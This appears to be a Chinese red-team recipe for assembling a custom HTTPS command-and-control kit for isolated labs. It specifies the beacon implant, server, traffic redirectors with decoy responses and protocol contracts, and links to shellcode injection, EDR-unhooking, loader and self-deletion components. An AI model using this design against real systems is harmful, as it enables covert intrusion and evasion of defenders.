# 最小 HTTP(S) C2 套件组装（R-C2X-D08）

本文是 [RED-C2X-HANDOFF.md](../../RED-C2X-HANDOFF.md) 中 R-C2X-D08 的组装配方：在已授权的隔离靶场或单机回环中，按 [公共约定](公共约定.md)（R-C2X-D02）、[协议与帧格式约定](../../知识库/网络流量/控制通道与远程任务/代码卡/协议与帧格式约定.md)（R-C2X-D03）和 [server/API契约.md](../../知识库/网络流量/控制通道与远程任务/代码卡/server/API契约.md)（R-C2X-D04）组装自研 HTTP(S) C2 的最小闭环：服务端启动 → 植入体注册 → 空轮询 → 操作端入队 → 植入体取任务 → 结果回传（含分片）→ 操作端查看终态 → 负向分支 → 断网退避重连 → 清理。

配方状态：文档核对（2026-12-24，核对对象与链接见第 3 节；证据状态按各卡卡头均为“文档核对”）。第 3 节核心链路与可选组件的卡文件均已交付：R-C2X-01、02、17、35、39、69、95、96、97、100、129–131、142–146 以及 [协议差异对照与对齐表](../../知识库/网络流量/控制通道与远程任务/代码卡/server/协议差异对照与对齐表.md)、[植入体整合](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/植入体整合.md)、[隔离靶场与证据规范](隔离靶场与证据规范.md)（D17）。但 95/96 服务端与 145 操作端尚未按 D03/D04 完成协议对齐（注册/轮询/入队路径、Bearer 与 `<URI>` 前缀、`lease_seconds`、`max_attempts`、`?wait=`、429、分片重组与 `/operator/*` 的实际差异逐项见对齐表），130/131/143/144 的重复 `main`/`Config`/`JsonParser` 也已由植入体整合胶水卡给出收敛入口但尚未编译联调。本文第 7 节端到端验收断言与 curl 序列是 **D03/D04 目标值：文档核对，未在隔离靶场执行**；未采集任何运行输出，不声称已完成端到端实测或已回填“靶场实测”。

## 1. 目标、适用范围与安全边界

目标：用最少组件完成一轮可验证的任务下发与结果回传，并能复现证书、超时、分片、字符集、鉴权、限流与断网重连等分支。

适用范围：

- 仅限已授权的隔离靶场、专用隔离网段或单机回环；靶机、操作端与服务端都由实验者控制。
- 服务端与靶机默认使用回环 `127.0.0.1`；跨主机时只使用隔离靶场私网地址，并在实验结束后恢复网络与主机快照。
- 目标系统版本按各卡前提：Windows 10/11 x64（MSVC 19.3x / Windows SDK 10.0.22621）、Go 1.22+ 服务端、OpenSSL 3.2+（本文命令按 3.5 手册核对）、curl 8.x、jq 1.7+、可选 nginx 1.26+。版本基线见 [公共约定](公共约定.md) 第 8 节。

安全边界：

- 全文只使用占位符（尖括号写法）与隔离靶场默认值或虚构示例值：`127.0.0.1`、`8443`、`/api/v1`、`lab-win01`、`labuser`、`imp-lab-0001`、`a1b2c3d4e5f60718`、`0f1e2d3c4b5a6978` 等。不写真实 C2 地址、真实域名、真实令牌、凭据、证书与私钥。
- `<AUTH_TOKEN>` 为必填密文值，16–256 字符，仅允许 `[A-Za-z0-9._~-]`；用 `openssl rand -hex 16` 在实验会话中生成 32 字符值，仅经 `CSKF_AUTH_TOKEN` 环境变量或未入库的本地配置文件注入。不写入源码、命令行参数、文档、日志或提交记录；需要排查时只记长度或 `***`。实验结束立即轮换或销毁。
- 自签 CA、服务端证书与私钥只在隔离靶场目录生成，不提交、不分发 `<TLS_CA>.key` 与 `<TLS_KEY>`，不写进抓包归档；实验结束删除并从测试机信任库移除。
- `<INSECURE>=true` 或 `curl -k` 只按 D04 第 9.4 节在无法导入 `<TLS_CA>` 的隔离靶场临时使用；启用前确认监听与客户端都在回环或专用隔离网段，启用时记 `tls.insecure` WARN，结束后轮换令牌并删除证书。不得写入生产模板、镜像或默认值。
- 开始前按 [隔离靶场与证据规范.md](隔离靶场与证据规范.md)（D17，已交付）为靶机与网络创建快照，记录系统版本、补丁、信任库条目、防火墙规则与代理设置；信任库、hosts、防火墙或代理的改动在清理时逐项恢复，快照、证据留存、脱敏与复验要求以 D17 为准。
- 可选卡 17、35、39 只针对自备测试进程或合法公开宿主，不针对第三方进程或真实资产；本配方的核心闭环不依赖这三张卡。

## 2. 拓扑与组件

### 2.1 拓扑与数据流

```text
[靶机植入体 R-C2X-01]
  HTTP轮询WinHTTP.exe（Windows 10/11 x64，MSVC 19.3x）
  无监听端口，仅出站 HTTPS；默认目标 <C2_HOST>=127.0.0.1、<C2_PORT>=8443
  请求：POST <URI>/register（独立 JSON）
        POST <URI>/poll    （beacon 信封）
        POST <URI>/result  （result 信封）
  头：  Authorization: Bearer <AUTH_TOKEN>
        Content-Type: application/json; charset=utf-8
        |
        | 直连，或（可选）经重定向器：
        |   [R-C2X-97 nginx stream ssl_preread] 按 SNI 透传 TLS，不终止 TLS
        |   [R-C2X-100 Cloudflare Worker]      按 Host/路径/UA 过滤后回源，未命中回诱饵 404
        |   重定向器监听 <PORT>（默认 8443；与 95 同机时改用其他空闲端口）
        v
[自研服务端 R-C2X-95]（Go 1.22+，按 D04 实现）
  监听 <LISTEN_HOST>:<C2_PORT>（默认 127.0.0.1:8443）
  证书 <TLS_CERT> / <TLS_KEY>；TLS 1.2–1.3；ALPN h2、http/1.1
  植入体端点：<URI>/register、<URI>/poll、<URI>/result
  操作端端点：<URI>/operator/tasks、<URI>/operator/sessions、
              <URI>/operator/tasks/<TASK_ID>
  健康检查：  <URI>/healthz（无鉴权）
        ^
        | HTTPS + Authorization: Bearer <AUTH_TOKEN>
        |
[操作端 R-C2X-145 / R-C2X-146 / curl 自检]
  145 操作端 CLI：查看会话、入队任务、查看结果
  146 端到端联调脚本：启动服务端与植入体/代理并断言
  curl 自检：本文章节 7 的序列
```

### 2.2 组件与端口占位

| 组件 | 对应卡 | 角色与数据流 | 监听端口或出站目标 | 关键配置 |
| --- | --- | --- | --- | --- |
| 靶机植入体 | R-C2X-01（已交付，文档核对）或 R-C2X-02（已交付，可选） | 出站轮询；先 `/register`，后按 `interval ± jitter` 周期 `/poll`，取到任务后 `/result`；多模块整合入口见 R-C2X-147 | 不监听；出站到 `<C2_HOST>:<C2_PORT>` | `c2_host`、`c2_port`、`uri`、`auth_token`、`beacon_interval`、`jitter`、`max_frame` |
| 可选重定向器 | R-C2X-97 或 R-C2X-100（已交付，文档核对） | 97 按 SNI 透传 TLS 到 `<C2_UPSTREAM>`；100 按 Host/路径/UA 过滤并回源，不回显堆栈 | 监听卡内 `<PORT>`（示例 8443）；客户端连接重定向器地址 | 97 用 nginx stream；100 用 Worker 环境变量；不改 D03 信封 |
| 自研服务端 | R-C2X-95（已交付，文档核对；当前为简化口径，`POST /register`、`GET /poll`、`POST /task`，无 `<URI>` 前缀、租约、429、分片与 `/operator/*`）与 R-C2X-96（DNS+HTTP 混合，独立简化口径） | 终止 TLS；D04 目标职责为 `/register`、`/poll`、`/result`、`/operator/*`、`/healthz`，维护会话、任务队列、租约与分片重组；实际差异见 [协议差异对照与对齐表](../../知识库/网络流量/控制通道与远程任务/代码卡/server/协议差异对照与对齐表.md) | 监听 `<LISTEN_HOST>:<C2_PORT>`，默认 `127.0.0.1:8443`（96 另监听 DNS 5353） | 95 现用 `operator_token`/`agent_token_seed`/`poll_interval`；D04 目标为 `auth_token`、`tls_cert`、`tls_key`、`lease_seconds`、`max_attempts`、`max_frame` |
| 操作端 CLI | R-C2X-145（已交付，文档核对；当前 `/api/*` + `OPERATOR_TOKEN`，未对齐 D04 `/operator/*`） | D04 目标：通过 `/operator/*` 查看会话、入队任务、查询结果；现按 `/api/*` 访问本地模拟服务端 | 不监听；出站到 `<C2_HOST>:<C2_PORT>` | D04 目标与植入体共用 `<AUTH_TOKEN>`（第 7 节）；现仅读 `OPERATOR_TOKEN` |
| 端到端联调脚本 | R-C2X-146（已交付，文档核对） | 启动进程内模拟控制端、`<SERVER_BIN>` 与植入体，按断言序列验证并清理；当前模拟端使用卡内简化端点，不等同完整 D04 服务端 | 本机临时回环端口 | 令牌由脚本临时环境注入，日志脱敏 |
| 植入体整合胶水卡 | R-C2X-147（已交付，文档核对） | 把 130/131/143/144 独立 `main`/`Config`/`JsonParser` 收敛到统一入口 `run_task_skeleton` → 任务分发 → 命令执行/文件分块 → 睡眠抖动 → 清理 | 不监听；复用 01 出站链路 | `<C2_HOST>`、`<URI>`、`CSKF_AUTH_TOKEN`、各模块卡配置键合入一份 `cskf.json` |

## 3. 卡清单（按组装顺序）

顺序按依赖排列：先服务端与植入体基线，再协议对齐与整合胶水，再任务分发/执行/分片/调度/清理，再操作端与联调；可选卡列在其后。下列卡文件均已交付（卡头证据状态统一为“文档核对”），直接以相对路径链接；“D04 目标”列表示按 D03/D04 应达到的接口，“实际口径”列标明当前卡内与目标的差异，逐项对照见 [协议差异对照与对齐表](../../知识库/网络流量/控制通道与远程任务/代码卡/server/协议差异对照与对齐表.md)。

核心链路：

| 编号 | 卡名与状态 | 职责 | 依赖与对接点 |
| --- | --- | --- | --- |
| R-C2X-95 | [自研HTTPC2服务端.md](../../知识库/网络流量/控制通道与远程任务/代码卡/server/自研HTTPC2服务端.md)；已交付（文档核对，简化口径） | Go 1.22+ 实现 HTTPS 监听、Bearer 鉴权、`POST /register`、`GET /poll`、`POST /result`、`POST /task`、`GET /healthz`、内存队列与结果 JSON 落盘 | D04 目标为 `<URI>` 前缀、`POST /poll` 信封、`lease_seconds`/`max_attempts`/429/分片重组与 `/operator/*`；当前实际口径使用 `agent_id`/`session_token`/`<OPERATOR_TOKEN>` 且无租约与分片，详见对齐表第 3 节 |
| R-C2X-96 | [自研DNS与HTTP混合C2服务端.md](../../知识库/网络流量/控制通道与远程任务/代码卡/server/自研DNS与HTTP混合C2服务端.md)；已交付（文档核对，独立简化口径） | DNS `<seq>.<session>.<domain>` 偏移分片 + HTTPS `POST /result`/`POST /task`/`GET /healthz`，上行按 `Start` 重装并与 HTTP 回传配对 | DNS 标签沿用 `DNSMessage`，无 D04 `/register`/`/poll`/`/operator/*` 与 D03 `seq`/`total` 信封分片；对齐建议见对齐表 |
| R-C2X-01 | [beacon/HTTP轮询WinHTTP.md](../../知识库/网络流量/控制通道与远程任务/代码卡/beacon/HTTP轮询WinHTTP.md)；已交付（文档核对） | WinHTTP 同步调用链完成注册、轮询、解析 `task` 信封、回传 `result` 信封、按 `interval ± jitter` 休眠与失败退避；内置 `echo` 骨架，其他命令返回 `rc=1`/`E_ARG` | D03/D04：`POST <URI>/register`、`POST <URI>/poll`、`POST <URI>/result`；`beacon`/`task`/`result`/`ack`/`error`；Bearer 头；系统信任库校验证书；配置字段 `c2_host`、`c2_port`、`uri`、`auth_token`、`beacon_interval`、`jitter`、`max_frame`；版本 `v=1`；仅单分片 |
| 对齐表 | [协议差异对照与对齐表.md](../../知识库/网络流量/控制通道与远程任务/代码卡/server/协议差异对照与对齐表.md)；已交付（文档核对） | 逐项对照 95/96 与 01/145 在注册/轮询/入队路径、Bearer、`<URI>`、`lease_seconds`、`max_attempts`、`?wait=`、429、分片重组、operator `/api/*` 的实际差异，并给出 D03/D04 目标值与修改建议 | 引用各卡文件与行号/字段名；另记 129 的 16 字节二进制信封与 D03/D04 的过渡映射 |
| R-C2X-147 | [implant/植入体整合.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/植入体整合.md)；已交付（文档核对，胶水卡） | 收敛 130/131/143/144 各自独立的 `main`/`Config`/`JsonParser` 为一个 `UnifiedConfig` 与 `main`：`run_task_skeleton` → 任务分发 → 命令执行/文件分块 → 睡眠抖动 → 退出清理 | 复用 01 的 WinHTTP 传输与 D02 配置/JSON 解析；129 的 `0x800x` 映射到 D03 `rc`/`err`；146 作为外部 Python 联调脚本调用，不参与 C++ 链接 |
| R-C2X-129 | [implant/任务分发器与命令路由表.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/任务分发器与命令路由表.md)；已交付（文档核对） | 解析植入体进程内的 16 字节小端头（`magic`、`version`、`opcode`、`flags`、`seq`、`payload_len` + CRC32），校验后按 `opcode` 路由 handler，返回约定错误码 | 进程内封装，不是 D03 的 4 字节长度前缀传输帧；由 R-C2X-147 把 D03 `task.data` 转为 16 字节帧并把 `0x800x` 映射为 `E_*` 短码，见对齐表第 4 节 |
| R-C2X-130 | [implant/命令执行与管道捕获.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/命令执行与管道捕获.md)；已交付（文档核对） | `CreatePipe` + `CreateProcessW` + Job Object 执行命令并合并捕获 stdout/stderr，按 `<timeout_s>` 超时强杀 | 由 R-C2X-147 的 `run_task_skeleton` 调用；`task.data.command`/`args`/`timeout_s` 来自 D04 第 4.2 节；结果 `{exit_code,stdout,stderr,truncated,timed_out}` 放入 `result.data`（`enc="json"`），外层 `rc` 只取 0–4 分类值，`err` 取 D03/D04 短码 |
| R-C2X-131 | [implant/文件分块上传下载.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/文件分块上传下载.md)；已交付（文档核对） | `.part` 临时文件、分块 `seq`/窗口/ack、SHA-256 校验与完成后原子改名；失败删除 `.part` | 卡内自建 4 字节长度前缀 + 24 字节头回环帧只用于状态机演示；接入 R-C2X-147 时映射到 D03/D04 `result` 信封 `seq`/`total`/`enc="b64"`，未收齐 202 + `ack.data={"received_chunks":n,"total":m}`，收齐 200 + `ack.data={"received":true,"task_state":"completed"}`；单任务 `total≤1024`、重组载荷 `≤64 MiB`、重组超时 120 秒 |
| R-C2X-142 | [implant/配置加载与热更新.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/配置加载与热更新.md)；已交付（文档核对，可选） | 配置 TLV/overlay 校验与热更新 | 可作为 R-C2X-147 配置层的运行期更新来源；当前整合卡不直接链接 |
| R-C2X-143 | [implant/睡眠与抖动调度器.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/睡眠与抖动调度器.md)；已交付（文档核对） | `interval × (1 + jitter%)` 睡眠（卡内为正向 `[0, JITTER_PCT]`）、`BCryptGenRandom` 抖动、连续失败指数退避、可告警分片等待、killdate 与时间窗 | 由 R-C2X-147 的 `sched::sleep_jitter` 调用；注意卡内正向抖动与 D02 `interval ± jitter%` 不同，整合时统一按 D02 口径配置；退出码 `10`（`killed_by_date`）由整合卡在清理后转为 D02 分类值 |
| R-C2X-144 | [implant/自删除与痕迹清理.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/自删除与痕迹清理.md)；已交付（文档核对） | 退出前销毁配置/密钥副本、清理自建临时文件与启动项、按需自删除；失败时保留回滚记录 | 由 R-C2X-147 在退出分支调用 `cleanup::scrub`；与本章节“清理与回滚”配合；不清理他人文件 |
| R-C2X-145 | [implant/操作端命令行.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/操作端命令行.md)；已交付（文档核对，未对齐 D04） | Python 3.11+ `argparse` 子命令：列出会话、入队任务、轮询任务结果、导出审计日志 | 当前实际调用 `<SERVER_URL>/api/sessions`、`POST /api/tasks`、`GET /api/tasks/<TASK_ID>`、`GET /api/logs`，令牌只读 `OPERATOR_TOKEN`，`401/403 → rc=3`；D04 目标为 `<URI>/operator/*`、共享 `<AUTH_TOKEN>`、`E_AUTH → rc=4`，详见对齐表第 3.1、3.2、3.9 节 |
| R-C2X-146 | [implant/端到端联调脚本.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/端到端联调脚本.md)；已交付（文档核对） | Python 3.11+ 单脚本启动进程内模拟控制端、`<SERVER_BIN>` 与植入体，断言健康检查、ECHO 往返、未知 opcode、分块哈希与超时，最后清理进程与临时文件 | 模拟端使用 D03 信封但端点为 `/poll`、`/result`、`/task`、`/health`（非完整 D04 `/operator/*`）；`--self-test` 可独立运行，不声称已对 95/96 实测；令牌只从临时环境注入；清理引用 D17 |

可选组件（不改变核心闭环；接入前先完成核心链路直连验收）：

| 编号 | 卡名与状态 | 职责 | 依赖与对接点 |
| --- | --- | --- | --- |
| R-C2X-97 | [SNI分流与TLS透传.md](../../知识库/网络流量/控制通道与远程任务/代码卡/重定向器/SNI分流与TLS透传.md)；已交付（文档核对） | 按 ClientHello 的 SNI 把流量分流到 `<C2_UPSTREAM>` 或诱饵 `<DECOY_UPSTREAM>`，全程不终止 TLS | nginx 1.26+ 且启用 stream、`ssl_preread`、`map`；`nginx -t` 校验；只改承载路径，不改 D03 信封与 D04 端点；客户端可见名（SNI/证书）仍须匹配 `<C2_HOST>` |
| R-C2X-100 | [Worker重定向与诱饵回退.md](../../知识库/网络流量/控制通道与远程任务/代码卡/重定向器/Worker重定向与诱饵回退.md)；已交付（文档核对） | 按 `Host`、路径前缀、UA 与方法过滤后带 `X-Origin-Key` 回源，否则返回诱饵 404 | 仅自建测试域名/账号；请求/响应体仍按 D04；`/register`、`/poll`、`/result` 路径不得改写；未命中不回显堆栈 |
| R-C2X-69 | [HTTP分阶段stager.md](../../知识库/网络流量/控制通道与远程任务/代码卡/transport/HTTP分阶段stager.md)；已交付（文档核对） | WinHTTP 下载 stage2，限制大小、校验 SHA-256 后写入 `<STAGE2_PATH>` 并交给执行单元 | D04 v1 没有 stage2 下载端点；stage2 由独立静态/实验室文件服务提供，和 `/register`/`/poll`/`/result` 分离；只做载荷获取，不承载任务信封 |
| R-C2X-17 | [QueueUserAPC注入.md](../../知识库/检测响应/免杀与终端规避/代码卡/注入/QueueUserAPC注入.md)；已交付（文档核对） | 向目标进程可告警线程队列写入 APC，使 shellcode 在 `SleepEx`/`NtTestAlert` 等可告警等待时执行 | 仅自建测试进程；占位符 `<TARGET_PID>`、`<TID>`、`<SHELLCODE_FILE>`；与 D03/D04 无接口字段；Sysmon 8/10 等观测见卡内 |
| R-C2X-35 | [ntdll重映射解除钩子.md](../../知识库/检测响应/免杀与终端规避/代码卡/规避/hook/ntdll重映射解除钩子.md)；已交付（文档核对） | 从 `\KnownDlls\ntdll.dll` 或 System32 映射干净副本，比对并回写目标进程 ntdll 的 `.text` | 仅自建隔离靶场进程；Windows 10/11 x64；与 D03/D04 无接口字段；关注 CFG/CET 与 EDR 对跨进程写入的监控 |
| R-C2X-39 | [加密载荷外壳.md](../../知识库/检测响应/免杀与终端规避/代码卡/loader/加密载荷外壳.md)；已交付（文档核对） | 生成侧用 XOR/RC4/AES 加密 shellcode 并存资源节；运行侧取密钥解密到 `VirtualAlloc` 后改为可执行页并调用 | 仅自备测试载荷；占位符 `<SHELLCODE_FILE>`、`<KEY_SOURCE>`；与 D03/D04 无接口字段；不引入真实恶意样本 |

已交付的可选替换客户端：[HTTPS beacon 与会话封装（WinINet）](../../知识库/网络流量/控制通道与远程任务/代码卡/beacon/HTTPS会话WinINet.md)（R-C2X-02）。它支持 `<TLS_CA>` 直接校验与 `--once` 单次验收，但只发送单分片结果；其 `<USER_AGENT>`/`user_agent` 是卡内按 D02 规则扩展的字段，不在 D02 固定表内，01 卡不读取该字段。

目录导航见 [控制通道与远程任务代码卡 README](../../知识库/网络流量/控制通道与远程任务/代码卡/README.md)、[控制通道与远程任务 README](../../知识库/网络流量/控制通道与远程任务/README.md)、[server README](../../知识库/网络流量/控制通道与远程任务/代码卡/server/README.md)、[implant README](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/README.md)；可选卡目录见 [免杀与终端规避代码卡 README](../../知识库/检测响应/免杀与终端规避/代码卡/README.md)。

## 4. 占位符取值表

取值与映射以 [公共约定](公共约定.md) 第 2 节为准。默认值只用于单机回环或隔离靶场；注入优先级为：命令行参数 > `CSKF_<NAME>` 环境变量 > JSON 配置文件字段（小写加下划线）> 编译期默认宏。`<AUTH_TOKEN>` 禁止编译期宏，也不接受命令行参数（01、02 卡均拒绝或忽略命令行令牌）。

| 占位符 | 类型 | 隔离靶场默认值 / 取值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 本配方用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<C2_HOST>` | host | `127.0.0.1`；1–253 字符，IPv4/IPv6 或域名，不含 scheme/端口/路径；靶场用回环或私网 | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` | 客户端目标主机、服务端证书 CN/SAN、SNI |
| `<C2_PORT>` | uint16 | `8443`；1–65535，非管理员建议 1024–65535 | `c2_port` | `CSKF_C2_PORT` | `CSKF_C2_PORT_DEFAULT` | 服务端 HTTPS 端口；客户端目标端口 |
| `<URI>` | string | `/api/v1`；以 `/` 开头，仅 `[A-Za-z0-9._~/-]`，1–256 字符，不含 `?`、`#`、空白与 `//` | `uri` | `CSKF_URI` | `CSKF_URI_DEFAULT` | 所有端点的公共前缀，后缀为 `/register`、`/poll`、`/result`、`/operator/*`、`/healthz` |
| `<API_BASE>` | url | `https://127.0.0.1:8443/api/v1`；绝对 URL，≤512 字符，末尾不带 `/`；默认等于 `scheme://<C2_HOST>:<C2_PORT><URI>`；经重定向器时取重定向器地址 | `api_base` | `CSKF_API_BASE` | `CSKF_API_BASE_DEFAULT` | 供支持该字段的卡使用；01 卡按 `c2_host`+`c2_port`+`uri` 拼接 |
| `<BEACON_INTERVAL>` | uint32 | `60`；单位秒，1–86400；实际间隔 = 间隔 ×（1 ± 抖动/100） | `beacon_interval` | `CSKF_BEACON_INTERVAL` | `CSKF_BEACON_INTERVAL_DEFAULT` | 注册请求的 `interval` 示例值与休眠基准 |
| `<JITTER>` | int | `20`；单位百分比，0–90，0 为固定周期 | `jitter` | `CSKF_JITTER` | `CSKF_JITTER_DEFAULT` | 注册请求的 `jitter` 示例值；实际休眠 48–72 秒（60 秒与 20% 时） |
| `<MAX_FRAME>` | uint32 | `1048576`；单位字节，1024–4194304（4 MiB 硬上限）；客户端与服务端取同一值 | `max_frame` | `CSKF_MAX_FRAME` | `CSKF_MAX_FRAME_DEFAULT` | HTTP 请求体与单帧上限；超限 HTTP 返回 413 `E_FRAME` 并关闭连接 |
| `<MAX_CHUNK>` | uint32 | `65536`；单位字节，1–1048576；单片载荷上限；编码后整条信封不得超过 `<MAX_FRAME>` | `max_chunk` | `CSKF_MAX_CHUNK` | `CSKF_MAX_CHUNK_DEFAULT` | 多分片结果/文件的单片载荷基准；超限时发送方降低实际分片大小 |
| `<FRAME_ENCODING>` | enum | 按通道；HTTP 使用 `json`（D03 第 4.3 节由 `Content-Type` 确定）；非 HTTP 通道两端必须一致 | `frame_encoding` | `CSKF_FRAME_ENCODING` | `CSKF_FRAME_ENCODING_DEFAULT` | 说明 HTTP 请求/响应直接是一条 JSON 信封，不加 4 字节前缀 |
| `<LEASE_SECONDS>` | uint32 | `60`；单位秒，1–3600；服务端任务租约时长 | `lease_seconds` | `CSKF_LEASE_SECONDS` | `CSKF_LEASE_SECONDS_DEFAULT` | 注册响应回显；租约到期后按 `max_attempts` 重投或转 `expired` |
| `<MAX_ATTEMPTS>` | uint32 | `3`；1–10；同一任务最多投递次数（含首次） | `max_attempts` | `CSKF_MAX_ATTEMPTS` | `CSKF_MAX_ATTEMPTS_DEFAULT` | 租约重投上限；超过后任务 `expired`、`rc=2`、`err=E_TIMEOUT` |
| `<AUTH_TOKEN>` | secret | 无默认，必填；16–256 字符，仅 `[A-Za-z0-9._~-]`；建议 `openssl rand -hex 16` 生成 32 字符；不回显、不入源码/日志/仓库 | `auth_token` | `CSKF_AUTH_TOKEN` | 禁止（不得编译进源码） | 所有植入体与操作端端点的 `Authorization: Bearer` 令牌；靶场结束轮换或吊销 |
| `<SESSION_ID>` | string | `a1b2c3d4e5f60718`（示例）；16 位小写十六进制或 `""`；服务端注册时生成，客户端只保存与回传 | `session_id` | `CSKF_SESSION_ID` | `CSKF_SESSION_ID_DEFAULT` | 对应 D03 信封 `sid`；注册响应取得，后续请求不得使用空串 |
| `<TASK_ID>` | string | `0f1e2d3c4b5a6978`（示例）；16 位小写十六进制或 `""`；服务端分配 | `task_id` | `CSKF_TASK_ID` | `CSKF_TASK_ID_DEFAULT` | 对应 D03 信封 `tid` 与 D04 操作端 `task_id` |
| `<TLS_PIN_SHA256>` | string | `""`（空）；64 位小写十六进制（服务端叶证书 DER 的 SHA-256）或空串；与 `<TLS_CA>` 同时配置时须同时通过；仅隔离靶场 | `tls_pin_sha256` | `CSKF_TLS_PIN_SHA256` | `CSKF_TLS_PIN_SHA256_DEFAULT` | 可选证书固定；由 `openssl x509 -noout -fingerprint -sha256` 去前缀与冒号并转小写得到 |
| `<INSECURE>` | bool | `false`；仅隔离靶场无法导入 `<TLS_CA>` 时显式设为 `true`，不得写入生产模板、镜像或默认值 | `insecure` | `CSKF_INSECURE` | `CSKF_INSECURE_DEFAULT` | 02 卡的靶场显式开关（WinINet 安全标志）；01 卡不读取，curl 对应 `-k` 仅按 D04 第 9.4 节临时使用 |
| `<TLS_CA>` | path | `./certs/ca.crt`；PEM 编码 X.509 实验 CA 证书，≤260 字符；只用于靶场校验 | `tls_ca` | `CSKF_TLS_CA` | `CSKF_TLS_CA_DEFAULT` | curl `--cacert`、02 卡 `tls_ca`、`openssl verify -CAfile`；01 卡需导入系统信任库 |
| `<TLS_CERT>` | path | `./certs/server.crt`；PEM 编码服务端证书，由实验 CA 签发，SAN 匹配 `<C2_HOST>` | `tls_cert` | `CSKF_TLS_CERT` | `CSKF_TLS_CERT_DEFAULT` | 服务端监听证书与 `/healthz` 等端点使用 |
| `<TLS_KEY>` | path | `./certs/server.key`；PEM 编码服务端私钥，≤260 字符；POSIX 权限 0600 或 Windows 仅当前用户可读；不提交、不写日志、不进抓包归档 | `tls_key` | `CSKF_TLS_KEY` | `CSKF_TLS_KEY_DEFAULT` | 服务端监听私钥 |
| `<CONFIG_FILE>` | path | `./cskf.json`；UTF-8 JSON 对象，≤1 MiB；入口路径由 `--config` > `CSKF_CONFIG` > 默认解析；显式指定但不存在退出 1（`E_ARG`） | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | 服务端/客户端可选配置文件；示例中 `auth_token` 留空 |
| `<LOG_FILE>` | path | `./cskf.jsonl`；JSON Lines，UTF-8 无 BOM，追加写 | `log_file` | `CSKF_LOG_FILE` | `CSKF_LOG_FILE_DEFAULT` | 服务端 JSON Lines 日志；01 卡日志固定写 stderr，不读取该字段 |
| `<LOG_LEVEL>` | enum | `INFO`；取值 `DEBUG`、`INFO`、`WARN`、`ERROR`；低于该级别不写 | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | 服务端与 02 卡日志过滤；01 卡日志级别固定输出 DEBUG 及以上 |
| `<LISTEN_HOST>` | host | `127.0.0.1`；监听地址，仅回环或隔离网段网卡；`0.0.0.0` 仅隔离靶场并配防火墙，结束后关闭监听并删除规则 | `listen_host` | `CSKF_LISTEN_HOST` | `CSKF_LISTEN_HOST_DEFAULT` | 服务端监听地址，默认与 `<C2_HOST>` 同为回环 |
| `<PORT>` | uint16 | `8443`；1–65535；表示当前卡操作对象的端口，不与 `<C2_PORT>` 混用 | `port` | `CSKF_PORT` | `CSKF_PORT_DEFAULT` | 可选重定向器（97/100）的监听端口占位；具体值按 97/100 卡，同机时换成其他空闲端口 |
| `<LOCAL_PORT>` | uint16 | `8080`；1–65535；本机监听端口，冲突时按卡内说明换端口并同步清理 | `local_port` | `CSKF_LOCAL_PORT` | `CSKF_LOCAL_PORT_DEFAULT` | 本地模拟服务端或联调临时监听使用；不要与 `<C2_PORT>` 冲突 |

其余 D02 表内占位符（如 `<TARGET_PID>`、`<TID>`、`<SHELLCODE_FILE>`、`<KEY_SOURCE>`、`<STAGE2_PATH>`、`<DLL_PATH>`、`<USER>`、`<PASS>` 等）只在对应可选卡或命令卡内按卡取值，本文不重新定义；`<TARGET_PID>` 等默认值同样只用于隔离靶场。

隔离靶场配置示例（`cskf.json`，合法 JSON，可复制后用 `jq -e . cskf.json >/dev/null` 校验；`auth_token` 留空，运行期用 `CSKF_AUTH_TOKEN` 注入；该文件不提交，清理时删除）：

```json
{
  "c2_host": "127.0.0.1",
  "c2_port": 8443,
  "uri": "/api/v1",
  "api_base": "https://127.0.0.1:8443/api/v1",
  "beacon_interval": 60,
  "jitter": 20,
  "max_frame": 1048576,
  "max_chunk": 65536,
  "frame_encoding": "json",
  "lease_seconds": 60,
  "max_attempts": 3,
  "auth_token": "",
  "tls_ca": "./certs/ca.crt",
  "tls_cert": "./certs/server.crt",
  "tls_key": "./certs/server.key",
  "tls_pin_sha256": "",
  "insecure": false,
  "log_file": "./cskf.jsonl",
  "log_level": "INFO",
  "listen_host": "127.0.0.1",
  "local_port": 8080
}
```

## 5. 契约对齐要点（D03 / D04）

- **HTTP 承载**：请求体或响应体直接是一条 UTF-8 JSON 信封，不加 4 字节长度前缀、不包数组；`Content-Type: application/json; charset=utf-8`（D03 写作 `application/json;charset=utf-8`，媒体类型参数空白等价，两者都接受）。HTTP 的 `Content-Length`/`chunked` 只决定消息边界，不得当作信封分片边界。信封必须是 UTF-8 无 BOM、顶层对象、无重复键、无 `NaN`/`Infinity`；未知字段必须忽略。
- **`POST <URI>/register`**：唯一不使用信封的植入体端点。请求体是独立 JSON 对象，必填 `v=1`、`implant_id`、`hostname`、`username`、`os`、`arch`、`pid`，可选 `interval`、`jitter`、`public_key`；同一 `implant_id` 复用原 `sid`。成功响应 `200` 是独立 JSON：`v=1`、`sid`（16 位小写十六进制）、`interval`、`jitter`、`max_frame`、`server_ts`、`lease_seconds`；鉴权为 `Authorization: Bearer <AUTH_TOKEN>`，不签发 `session_token`。重复注册把该会话 `last_poll_at` 置 0，使注册后的第一次 `/poll` 立即允许。
- **`POST <URI>/poll`**：请求体是 `beacon` 信封：`v=1`、`type="beacon"`、`sid` 非空、`tid=""`、`seq=0`、`total=1`、`enc="json"`、`ts`（Unix 毫秒整数）、`data` 对象含 `status`（`idle` 或 `busy`），可选 `load`、`last_rc`、`ack_tid`。无任务返回 `204` 且无响应体、无 `Content-Type` 与 `Content-Length`；有任务返回 `200` 与单分片 `task` 信封：`type="task"`、`tid` 16 位小写十六进制、`seq=0`、`total=1`、`enc="json"`、`data={"command","args","timeout_s"}`。`?wait=<秒>` 长轮询取值 0–30，默认 0。
